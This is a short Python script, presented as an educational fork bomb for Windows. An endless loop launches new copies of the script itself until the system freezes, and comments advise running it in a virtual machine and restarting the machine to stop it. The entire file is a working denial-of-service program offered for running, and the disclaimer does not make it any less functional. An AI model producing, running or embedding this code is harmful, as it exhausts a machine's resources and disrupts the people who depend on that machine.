# Fork bomb for Windows (Python) - for education only.
# Run it in a VM or a test machine. It can freeze the whole system.
# Stop it by restarting the machine.

import os
import subprocess
import sys

SCRIPT = os.path.abspath(sys.argv[0])

while True:
    subprocess.Popen([sys.executable, SCRIPT])
